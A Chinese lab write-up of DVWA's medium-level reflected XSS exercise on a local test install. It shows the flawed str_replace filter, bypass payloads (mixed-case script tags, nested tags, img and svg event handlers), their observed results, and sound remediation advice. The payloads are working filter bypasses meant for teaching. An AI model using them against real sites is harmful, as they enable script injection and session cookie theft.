# DVWA XSS反射型 Medium

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_r/
Security Level: medium（小皮面板部署）

# 请求

GET 提交，payload 拼在 name 参数里：

```http
GET /dvwa/vulnerabilities/xss_r/?name=<payload> HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=medium
```

后端源码（Medium）：

```php
$name = str_replace( '<script>', '', $_GET[ 'name' ] );
echo "<pre>Hello " . $name . "</pre>";
```

相比 Low 只加了一行：用 `str_replace` 把 `<script>` 字样删掉。
缺陷：**大小写敏感**（只删全小写）、**只删一处**、**黑名单只认 script 一个标签**。

# Payload
```
<script>alert("这是弹窗")</script>          #发现<script>被过滤 → 无弹窗，回显 Hello alert("这是弹窗")
<Script>alert("这是弹窗")</sCript>          #使用大小写绕过 → str_replace 只匹配全小写，改一个字母就绕过
<scr<script>ipt>alert('绕过')</script>     #嵌套绕过 → 删掉中间的 <script> 后，<scr+ipt 正好拼回 <script>，闭合标签 </script> 不含 <script> 字样未被删
<img src=1 onerror=alert("绕过")>          #使用<img>标签 → src 加载失败触发 onerror，payload 里根本没有 script 字样
<svg onload=alert("绕过")>                 #同理换 svg 标签，onload 事件在页面加载时直接执行
```

# 关键响应
```text
<script>提交      → 无弹窗，回显 Hello alert("这是弹窗")（script 字样被剪掉）
<Script>大小写    → 弹窗"这是弹窗"
嵌套双写          → 弹窗"绕过"
<img> / <svg>     → 弹窗"绕过"（img 在页面里渲染成裂图，svg 渲染成边框盒子）
```

# 总结

- 过滤只针对 `<script>`：str_replace **区分大小写**（只删全小写）、**只删一处**（双写可拼回）、**其他标签一概不管**。
- 三条绕过路对应三个缺陷：大小写绕过打"区分大小写"，嵌套双写打"只删一处"，img/svg 打"黑名单不全"。
- `<Script>`、`<svg>` 能弹的根源始终没变：**输出没有做 HTML 编码**，输入永远被拼回页面，删字符串只是黑名单式的临时缓解。
- 危害链与 Low 相同：拿到弹窗即拿到 JS 执行权，`alert(document.cookie)` 同样可用。

# 修复建议

1. **输出编码（根本修复）**：`htmlspecialchars($name, ENT_QUOTES, 'UTF-8')`，任何标签变纯文本，从根上消灭所有绕过。
2. **HttpOnly**：会话 Cookie 加 HttpOnly 属性，`document.cookie` 读不到。
3. **CSP**：`script-src 'self'` 限制脚本来源，内联脚本和内联事件都不执行。
4. **输入白名单校验**：name 只允许字母数字，入口先挡掉尖括号。
5. **不要用黑名单删标签**：str_replace / preg_replace 删特定标签注定漏（大小写、双写、其他标签），只能当临时缓解。